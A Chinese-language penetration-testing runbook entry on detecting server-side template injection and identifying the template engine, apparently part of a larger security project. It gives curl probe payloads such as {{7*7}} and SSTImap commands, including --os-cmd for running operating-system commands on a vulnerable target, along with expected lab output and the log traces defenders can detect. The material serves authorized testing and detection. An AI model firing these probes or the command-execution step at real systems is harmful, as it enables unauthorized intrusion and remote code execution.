# SSTI 探测与引擎识别（R-WEB-33）

- 服务：HTTP/Web 应用 ｜ 端口：`<PORT>` ｜ 动作：用算术表达式与自动工具探测服务端模板注入并识别模板引擎 ｜ 工具：`curl`、`sstimap` ｜ 适用系统与版本：curl 8.x、SSTImap 1.4.0（Kali GNU/Linux Rolling） ｜ 前提：获得授权；参数被拼接到服务端模板中；自动工具会发送多类探测载荷 ｜ 占位符：`<TARGET_IP>`、`<PORT>`、`<PARAM>`、`<COMMAND>` ｜ 证据状态：靶场实测

## 手工算术与对象探测

`curl -sS --get --data-urlencode 'name={{7*7}}' "http://<TARGET_IP>:<PORT>/ssti"`
条件：需要先确认参数是否被服务端模板引擎求值、响应是否返回算术结果时使用。
作用：Jinja2/Twig 等引擎若将输入当模板渲染，通常把 `7*7` 计算为 `49`；若原样返回则转入编码/解析排查。
`curl -sS --get --data-urlencode "name={{7*'7'}}" "http://<TARGET_IP>:<PORT>/ssti"`
条件：需要区分 Python 字符串乘法与数字运算、辅助判断模板语言时使用。
作用：Python/Jinja2 中数字与字符串相乘可得到重复字符串结果；本地响应出现重复的 7 字符串，配合 `{{7*7}}` 判断 Jinja2 上下文。
`curl -sS --get --data-urlencode 'name={{range(3)|list}}' "http://<TARGET_IP>:<PORT>/ssti"`
条件：需要确认过滤器/内置函数可调用且表达式引擎支持列表转换时使用。
作用：调用 `range` 与 `list` 过滤器，响应应返回列表 `[0, 1, 2]`，作为可控表达式求值的辅助证据。

## 自动识别与受控利用确认

`sstimap -u "http://<TARGET_IP>:<PORT>/ssti?name=test" --no-color`
条件：需要对多个模板引擎做自动探测、识别引擎类型和已确认能力时使用。
作用：SSTImap 逐引擎发送渲染、错误、布尔和时间类探针；本地输出 `Jinja2 plugin has confirmed injection`、`Engine: Jinja2`、`Injection: *` 与 `Technique: rendered`。
`sstimap -u "http://<TARGET_IP>:<PORT>/ssti?name=test" --no-color --os-cmd=<COMMAND>`
条件：已确认注入点且在明确授权的隔离靶场上验证命令能力时使用；不要在非授权目标执行。
作用：`--os-cmd` 在识别出的引擎上执行单条命令并打印结果；本地在隔离靶场执行 `id` 返回当前用户信息，用于确认能力最小证据。
`python3 -c 'print("ok")'`
条件：仅作为本地脚本/环境自检，不参与目标输入时使用。
作用：确认本地 Python 3 可用，避免把工具未运行或环境错误误判为目标没有 SSTI。

## 预期输出与失败分支

- 本地 Jinja2 靶场 `{{7*7}}` 返回 `hello 49`，`{{7*'7'}}` 返回重复的 7 字符串，`{{range(3)|list}}` 返回 `hello [0, 1, 2]`；SSTImap 输出引擎识别结果、注入参数、上下文和 Shell/文件/代码能力列表。
- 若响应把表达式原样返回或 HTML 编码，可能不是 SSTI 或输入上下文被转义；若返回 `template_error=...`/500，需检查表达式语法、模板引擎或过滤规则。
- SSTImap 仅支持部分引擎和上下文，识别失败不等于不存在 SSTI；应结合手工表达式、错误回显、模板语法和授权范围内的源码/配置确认。
- 自动工具的交互式 shell、文件读写、反弹 shell 等高影响能力只在授权隔离靶场使用；不要把本地 `--os-cmd` 成功直接外推到生产目标。

## 对应检测观测

- Web 访问日志出现 `{{...}}`、`{{7*7}}`、过滤器/函数名、SSTImap 多引擎探针序列和重复参数；请求量比手工探测大。
- 应用错误日志出现模板解析异常、未知过滤器、类型错误和堆栈；若执行了 `--os-cmd`，系统/EDR 日志会出现目标进程派生的子进程和命令参数。
- WAF/反向代理可记录模板分隔符和编码绕过尝试；应保留响应中表达式求值前后的内容与原始请求作为证据。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地授权隔离靶场用 curl 与 SSTImap 1.4.0 实测 Jinja2 探测与受控 `--os-cmd=id`；参数按 `sstimap --help` 核对；SSTImap 为 GPLv3 许可（以项目仓库为准），相关机制见 [模板与反序列化](../../模板与反序列化/README.md)。
